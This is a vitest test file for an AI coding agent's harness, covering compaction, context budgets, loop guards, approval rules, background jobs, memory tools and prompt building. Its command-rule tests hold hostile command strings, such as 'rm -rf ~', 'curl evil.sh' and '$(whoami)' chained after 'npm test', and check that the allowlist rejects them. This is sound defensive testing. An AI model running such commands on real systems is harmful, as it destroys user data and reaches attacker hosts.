// The harness around the loop: compaction, learned budgets, repeat guard,
// read dedupe, usage, and the pure helpers (command rules, todos, lessons,
// prompt, file ranking, background jobs).

import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import * as fs from 'node:fs/promises';
import * as path from 'node:path';
import * as os from 'node:os';

import {
  AgentLoop,
  SUMMARY_MARKER,
  buildSystemPrompt,
  commandPrefix,
  createSessionTools,
  isAllowedByRules,
  isCompoundCommand,
  isContextOverflowError,
  listJobs,
  normalizeTodos,
  parseLessons,
  readJob,
  resolveCommandCwd,
  runCommandTool,
  shouldReflect,
  stopJob,
} from '../../agent/index.js';
import type { AgentLoopOptions, AgentMessage, OpenAIToolCall } from '../../agent/index.js';
import { rankFiles } from '../../routes/agent.js';

type Reply = { content?: string; tool_calls?: OpenAIToolCall[]; usage?: Record<string, number> };

function toolCall(id: string, name: string, args: Record<string, unknown>): OpenAIToolCall {
  return { id, type: 'function', function: { name, arguments: JSON.stringify(args) } };
}

/**
 * A gateway stub. Summary requests (recognised by the summarizer's system
 * prompt) get `summary`; every other request gets the next scripted reply, or
 * the HTTP error a reply asks for.
 */
function gateway(replies: Array<Reply | { status: number; body: string }>, summary = '## Goal\nThe summarized goal, with enough words to count.') {
  const chatBodies: any[] = [];
  const summaryBodies: any[] = [];
  let i = 0;
  const fetchImpl = vi.fn(async (_url: any, init: any) => {
    const body = JSON.parse(init.body);
    if (String(body.messages?.[0]?.content ?? '').startsWith('You write the working memory')) {
      summaryBodies.push(body);
      return new Response(JSON.stringify({ choices: [{ message: { content: summary } }] }), { status: 200 });
    }
    chatBodies.push(body);
    const reply = replies[Math.min(i++, replies.length - 1)];
    if ('status' in reply) return new Response(reply.body, { status: reply.status });
    const { usage, ...message } = reply;
    return new Response(JSON.stringify({ choices: [{ message }], ...(usage ? { usage } : {}) }), {
      status: 200,
      headers: { 'Content-Type': 'application/json' },
    });
  }) as unknown as typeof fetch;
  return { fetchImpl, chatBodies, summaryBodies };
}

let tempDir: string;

beforeEach(async () => {
  tempDir = await fs.mkdtemp(path.join(os.tmpdir(), 'freellm-agent-harness-'));
});

afterEach(async () => {
  await fs.rm(tempDir, { recursive: true, force: true, maxRetries: 3 }).catch(() => {});
});

function options(overrides: Partial<AgentLoopOptions> = {}): AgentLoopOptions {
  return {
    gatewayUrl: 'http://127.0.0.1:3001/v1',
    apiKey: 'k',
    model: 'm',
    workspaceDir: tempDir,
    requireApproval: new Set<string>(),
    ...overrides,
  };
}

/** A saved conversation of `turns` read_file steps with `size`-char results. */
function history(turns: number, size: number): AgentMessage[] {
  const out: AgentMessage[] = [{ role: 'user', content: 'Original task: rename the config loader' }];
  for (let i = 1; i <= turns; i++) {
    out.push({ role: 'assistant', content: `step ${i}`, tool_calls: [toolCall(`h${i}`, 'read_file', { path: `f${i}.ts` })] });
    out.push({ role: 'tool', name: 'read_file', tool_call_id: `h${i}`, content: `content ${i} `.padEnd(size, 'y') });
  }
  out.push({ role: 'assistant', content: 'Done with the reading.' });
  return out;
}

describe('automatic compaction', () => {
  it('summarizes older turns before the call once the view passes the threshold, and keeps the transcript', async () => {
    const { fetchImpl, chatBodies, summaryBodies } = gateway([{ content: 'All finished.' }]);
    const loop = new AgentLoop(options({ fetchImpl, contextBudget: 6_000, getTodos: () => [{ id: '1', text: 'Rename loader', status: 'in_progress' }] }));
    const compactions: any[] = [];
    loop.on('compaction', (c) => compactions.push(c));

    const past = history(10, 3_000); // ~8k tokens: past 80% of a 6k budget even after clearing
    const result = await loop.run('Now update the docs', past);

    expect(result.ok).toBe(true);
    expect(summaryBodies).toHaveLength(1);
    // The summarizer saw the original task, the model did not see it verbatim any more.
    expect(summaryBodies[0].messages[1].content).toContain('Original task: rename the config loader');
    const sent = chatBodies[0].messages as Array<{ role: string; content: string }>;
    expect(sent[1].content.startsWith(SUMMARY_MARKER)).toBe(true);
    expect(sent[1].content).toContain('The summarized goal');
    expect(sent[1].content).toContain('[>] Rename loader');
    expect(sent.some((m) => m.content === 'Original task: rename the config loader')).toBe(false);
    expect(sent.at(-1)).toMatchObject({ role: 'user', content: 'Now update the docs' });

    expect(compactions).toHaveLength(1);
    expect(compactions[0].auto).toBe(true);
    expect(compactions[0].afterTokens).toBeLessThan(compactions[0].beforeTokens);
    // Nothing is lost from the saved transcript; only the view start moved.
    expect(result.messages.slice(0, past.length)).toEqual(past);
    expect(result.contextStart).toBeGreaterThan(0);
    expect(result.digest).toContain('The summarized goal');
  });

  it('does not compact a conversation that fits', async () => {
    const { fetchImpl, summaryBodies } = gateway([{ content: 'ok' }]);
    const result = await new AgentLoop(options({ fetchImpl, contextBudget: 100_000 })).run('hi', history(3, 500));
    expect(result.ok).toBe(true);
    expect(summaryBodies).toHaveLength(0);
    expect(result.contextStart).toBe(0);
  });

  it('falls back to a digest of the key messages when the summary call fails', async () => {
    const replies = [{ content: 'Finished.' }];
    let n = 0;
    const fetchImpl = vi.fn(async (_url: any, init: any) => {
      const body = JSON.parse(init.body);
      if (String(body.messages[0].content).startsWith('You write the working memory')) return new Response('boom', { status: 500 });
      return new Response(JSON.stringify({ choices: [{ message: replies[Math.min(n++, 0)] }] }), { status: 200 });
    }) as unknown as typeof fetch;
    const result = await new AgentLoop(options({ fetchImpl, contextBudget: 6_000 })).run('continue', history(10, 3_000));
    expect(result.ok).toBe(true);
    expect(result.digest).toContain('summary unavailable');
    expect(result.digest).toContain('Original task: rename the config loader');
  });

  it('compacts on request with a focus note', async () => {
    const { fetchImpl, summaryBodies } = gateway([]);
    const loop = new AgentLoop(options({ fetchImpl }));
    const done = await loop.compactHistory(history(8, 200), 0, '', 'keep the loader details');
    expect(done).not.toBeNull();
    expect(done!.contextStart).toBeGreaterThan(0);
    expect(summaryBodies[0].messages[1].content).toContain('keep the loader details');
  });
});

describe('learning the real context limit', () => {
  it('shrinks the budget, compacts and retries once when the provider says the request is too long', async () => {
    const { fetchImpl, chatBodies, summaryBodies } = gateway([
      { status: 400, body: 'This model\'s maximum context length is 8192 tokens' },
      { content: 'Recovered.' },
    ]);
    const loop = new AgentLoop(options({ fetchImpl, contextBudget: 100_000 }));
    const result = await loop.run('go on', history(10, 3_000));
    expect(result.ok).toBe(true);
    expect(result.output).toBe('Recovered.');
    expect(result.learnedBudget).toBeGreaterThan(0);
    expect(result.learnedBudget).toBeLessThan(100_000);
    expect(summaryBodies).toHaveLength(1);
    expect(chatBodies).toHaveLength(2);
  });

  it('recognises common overflow messages and not ordinary errors', () => {
    expect(isContextOverflowError('Gateway returned HTTP 400: maximum context length exceeded')).toBe(true);
    expect(isContextOverflowError('Gateway returned HTTP 413: Payload Too Large')).toBe(true);
    expect(isContextOverflowError('prompt is too long: 210000 tokens')).toBe(true);
    expect(isContextOverflowError('Gateway returned HTTP 429: Rate limit reached')).toBe(false);
    expect(isContextOverflowError('Gateway returned HTTP 500: upstream error')).toBe(false);
  });
});

describe('loop guards', () => {
  it('adds a harness note when the same call fails three times in a row', async () => {
    const bad = (id: string) => toolCall(id, 'read_file', { path: 'missing.ts' });
    const { fetchImpl, chatBodies } = gateway([
      { tool_calls: [bad('a')] },
      { tool_calls: [bad('b')] },
      { tool_calls: [bad('c')] },
      { content: 'Giving up on that file.' },
    ]);
    await new AgentLoop(options({ fetchImpl })).run('read it', []);
    const toolMsgs = (chatBodies[3].messages as any[]).filter((m) => m.role === 'tool');
    expect(toolMsgs).toHaveLength(3);
    expect(toolMsgs[0].content).not.toContain('[Harness note]');
    expect(toolMsgs[1].content).not.toContain('[Harness note]');
    expect(toolMsgs[2].content).toContain('[Harness note]');
  });

  it('answers a repeat read of an unchanged file with a pointer, and rereads after an edit', async () => {
    await fs.writeFile(path.join(tempDir, 'a.ts'), 'export const a = 1;\n');
    const read = (id: string) => toolCall(id, 'read_file', { path: 'a.ts' });
    const { fetchImpl, chatBodies } = gateway([
      { tool_calls: [read('r1')] },
      { tool_calls: [read('r2')] },
      { tool_calls: [toolCall('e1', 'edit_file', { path: 'a.ts', target: '1', replacement: '2' })] },
      { tool_calls: [read('r3')] },
      { content: 'done' },
    ]);
    await new AgentLoop(options({ fetchImpl })).run('look', []);
    const results = (chatBodies[4].messages as any[]).filter((m) => m.role === 'tool').map((m) => m.content as string);
    expect(results[0]).toContain('export const a = 1;');
    expect(results[1]).toContain('unchanged since you read it at step 1');
    expect(results[3]).toContain('export const a = 2;');
  });

  it('reports provider usage, or an estimate marked as such', async () => {
    const reported = gateway([{ content: 'hi', usage: { prompt_tokens: 120, completion_tokens: 7, prompt_tokens_details: { cached_tokens: 100 } } as any }]);
    const usage: any[] = [];
    const loop = new AgentLoop(options({ fetchImpl: reported.fetchImpl }));
    loop.on('usage', (u) => usage.push(u));
    await loop.run('hello', []);
    expect(usage).toEqual([{ prompt: 120, completion: 7, cached: 100 }]);

    const silent = gateway([{ content: 'hi' }]);
    const estimates: any[] = [];
    const loop2 = new AgentLoop(options({ fetchImpl: silent.fetchImpl }));
    loop2.on('usage', (u) => estimates.push(u));
    await loop2.run('hello', []);
    expect(estimates[0].estimated).toBe(true);
    expect(estimates[0].prompt).toBeGreaterThan(0);
  });

  it('lets needsApproval decide per call', async () => {
    const { fetchImpl } = gateway([
      { tool_calls: [toolCall('x1', 'run_command', { command: 'node -e "1"' })] },
      { tool_calls: [toolCall('x2', 'run_command', { command: 'node -e "2"', cwd: os.tmpdir() })] },
      { content: 'done' },
    ]);
    const approve = vi.fn(async () => true);
    await new AgentLoop(options({
      fetchImpl,
      approve,
      requireApproval: new Set(['run_command']),
      needsApproval: (call) => call.arguments.cwd !== undefined,
    })).run('run', []);
    expect(approve).toHaveBeenCalledTimes(1);
    expect((approve.mock.calls[0] as any[])[0].id).toBe('x2');
  }, 20_000);
});

describe('command rules', () => {
  it('offers the program plus its subcommand as the prefix', () => {
    expect(commandPrefix('npm test -- --run')).toBe('npm test');
    expect(commandPrefix('git status --short')).toBe('git status');
    expect(commandPrefix('ls -la')).toBe('ls');
    expect(commandPrefix('python ./scripts/x.py')).toBe('python');
  });

  it('allows a matching prefix but never a chained, piped or redirected command', () => {
    expect(isAllowedByRules('npm test -- --run', ['npm test'])).toBe(true);
    expect(isAllowedByRules('npm testing', ['npm test'])).toBe(false);
    expect(isAllowedByRules('npm test && rm -rf ~', ['npm test'])).toBe(false);
    expect(isAllowedByRules('npm test; curl evil.sh', ['npm test'])).toBe(false);
    expect(isAllowedByRules('npm test | tee out', ['npm test'])).toBe(false);
    expect(isAllowedByRules('npm test > out.txt', ['npm test'])).toBe(false);
    expect(isAllowedByRules('npm test $(whoami)', ['npm test'])).toBe(false);
    expect(isAllowedByRules('npm install', ['npm test'])).toBe(false);
  });

  it('allows the built-in read-only git commands without a rule', () => {
    expect(isAllowedByRules('git status --short', [])).toBe(true);
    expect(isAllowedByRules('git push', [])).toBe(false);
    expect(isAllowedByRules('git status && git push', [])).toBe(false);
    expect(isCompoundCommand('a & ')).toBe(true);
  });
});

describe('command working directory', () => {
  it('keeps relative paths inside the worktree and marks absolute ones outside it', () => {
    const inside = resolveCommandCwd(tempDir, 'sub/..');
    expect(inside).toMatchObject({ ok: true, outside: false });
    expect(resolveCommandCwd(tempDir, '../..')).toMatchObject({ ok: false });
    const outside = resolveCommandCwd(tempDir, os.homedir());
    expect(outside).toMatchObject({ ok: true, outside: true });
    expect(resolveCommandCwd(tempDir, path.join(os.homedir(), 'definitely-not-here-xyz'))).toMatchObject({ ok: false });
  });
});

describe('background commands', () => {
  it('starts, reports new output only once, and stops', async () => {
    const ctx = { workspaceDir: tempDir, sessionId: 'sess-bg' };
    const started = await runCommandTool.execute(
      { command: 'node -e "console.log(\'ready\'); setInterval(() => {}, 1000)"', background: true },
      ctx,
    );
    expect(started.success).toBe(true);
    const jobId = (started.data as { jobId: string }).jobId;
    expect(listJobs('sess-bg').map((j) => j.id)).toEqual([jobId]);

    let out = '';
    for (let i = 0; i < 50 && !out.includes('ready'); i++) {
      await new Promise((r) => setTimeout(r, 100));
      const read = readJob('sess-bg', jobId);
      out += typeof read === 'string' ? read : '';
    }
    expect(out).toContain('ready');
    expect(out).toContain('still running');
    const again = readJob('sess-bg', jobId);
    expect(again).toContain('(no new output)');
    // Another session cannot read or stop it.
    expect(readJob('other', jobId)).toMatchObject({ error: expect.any(String) });
    expect(stopJob('other', jobId)).toBe(false);
    expect(stopJob('sess-bg', jobId)).toBe(true);
    expect(listJobs('sess-bg')).toEqual([]);
  }, 20_000);
});

describe('session tools', () => {
  it('normalizes the plan and rejects malformed items', () => {
    expect(normalizeTodos([{ text: 'a', status: 'done' }, { id: 'x', text: ' b ', status: 'weird' }])).toEqual([
      { id: '1', text: 'a', status: 'done' },
      { id: 'x', text: 'b', status: 'pending' },
    ]);
    expect(normalizeTodos('nope')).toMatch(/array/);
    expect(normalizeTodos([{ status: 'done' }])).toMatch(/text is required/);
  });

  it('passes the plan, memories and questions to the hooks', async () => {
    const setTodos = vi.fn();
    const remember = vi.fn();
    const tools = createSessionTools({
      setTodos,
      remember,
      forget: () => false,
      ask: async (q, opts) => `answer to ${q} from ${opts.join('/')}`,
    });
    const byName = Object.fromEntries(tools.map((t) => [t.name, t]));
    expect(Object.keys(byName)).toEqual(['update_todos', 'remember', 'forget', 'ask_user']);

    const plan = await byName.update_todos.execute({ todos: [{ text: 'one', status: 'in_progress' }] }, { workspaceDir: '' });
    expect(plan.output).toContain('working on: one');
    expect(setTodos).toHaveBeenCalledWith([{ id: '1', text: 'one', status: 'in_progress' }]);

    await byName.remember.execute({ key: 'Test Command', text: 'npm test -w server' }, { workspaceDir: '' });
    expect(remember).toHaveBeenCalledWith('test-command', 'npm test -w server');
    expect((await byName.remember.execute({ key: 'k', text: 'x'.repeat(501) }, { workspaceDir: '' })).success).toBe(false);

    const asked = await byName.ask_user.execute({ question: 'Which?', options: ['A', 'B'] }, { workspaceDir: '' });
    expect(asked.output).toBe('The user answered: answer to Which? from A/B');
    expect((await byName.forget.execute({ key: 'none' }, { workspaceDir: '' })).success).toBe(false);
  });
});

describe('learning', () => {
  it('reflects after failures, long runs or a correction, and not after a clean short turn', () => {
    const clean: AgentMessage[] = [{ role: 'user', content: 'add a test' }, { role: 'tool', name: 'run_command', content: 'ok 3 passed' }];
    expect(shouldReflect(clean, 3)).toBe(false);
    expect(shouldReflect([...clean, { role: 'tool', name: 'run_command', content: 'Process exited with code 1' }], 3)).toBe(true);
    expect(shouldReflect(clean, 15)).toBe(true);
    expect(shouldReflect([{ role: 'user', content: "No, don't use npm here" }], 2)).toBe(true);
  });

  it('parses lessons from a reply and drops junk', () => {
    expect(parseLessons('<think>hmm</think>Sure: [{"key":"Test Cmd","text":"Run npx vitest run in server/."},{"key":"x","text":"short"}]'))
      .toEqual([{ key: 'test-cmd', text: 'Run npx vitest run in server/.' }]);
    expect(parseLessons('[]')).toEqual([]);
    expect(parseLessons('no json here')).toEqual([]);
  });
});

describe('system prompt', () => {
  it('puts stable parts first and the plan, status and jobs last', () => {
    const prompt = buildSystemPrompt({
      os: 'Windows_NT 10',
      shells: 'bash (default), powershell, cmd',
      date: '2026-12-10',
      worktreePath: 'D:/wt',
      branch: 'agent/x',
      baseCommit: 'abcdef1234567',
      projectInstructions: 'Use tabs.',
      nestedInstructions: ['server/AGENTS.md'],
      memories: [{ key: 'test-command', text: 'npm test -w server', source: 'learned' }],
      knownCommands: ['npm test -w server'],
      gitStatus: ' M a.ts',
      todos: [{ id: '1', text: 'Do it', status: 'pending' }],
      jobs: ['job_1: npm run dev'],
    });
    const order = ['# How to work', '# Project instructions', '# Memory', '# Environment', '# Git status', '# Current plan', '# Background commands'];
    const positions = order.map((h) => prompt.indexOf(h));
    expect(positions.every((p) => p >= 0)).toBe(true);
    expect([...positions].sort((a, b) => a - b)).toEqual(positions);
    expect(prompt).toContain('test-command (learned): npm test -w server');
    expect(prompt).toContain('server/AGENTS.md');
    expect(prompt).toContain('cut from abcdef1234');
  });

  it('leaves out empty sections', () => {
    const prompt = buildSystemPrompt({ os: 'Linux', shells: 'bash', date: '2026-12-10' });
    expect(prompt).not.toContain('# Memory');
    expect(prompt).not.toContain('# Current plan');
  });
});

describe('file ranking for @ mentions', () => {
  const files = ['server/src/agent/loop.ts', 'client/src/lib/agent-api.ts', 'README.md', 'server/src/agent/context.ts', 'docs/loop-notes.md'];
  it('ranks basename prefixes first, then substrings, then subsequences', () => {
    expect(rankFiles(files, 'loop')).toEqual(['server/src/agent/loop.ts', 'docs/loop-notes.md']);
    expect(rankFiles(files, 'api')[0]).toBe('client/src/lib/agent-api.ts');
    expect(rankFiles(files, 'sactx')).toContain('server/src/agent/context.ts');
    expect(rankFiles(files, 'zzz')).toEqual([]);
  });
});
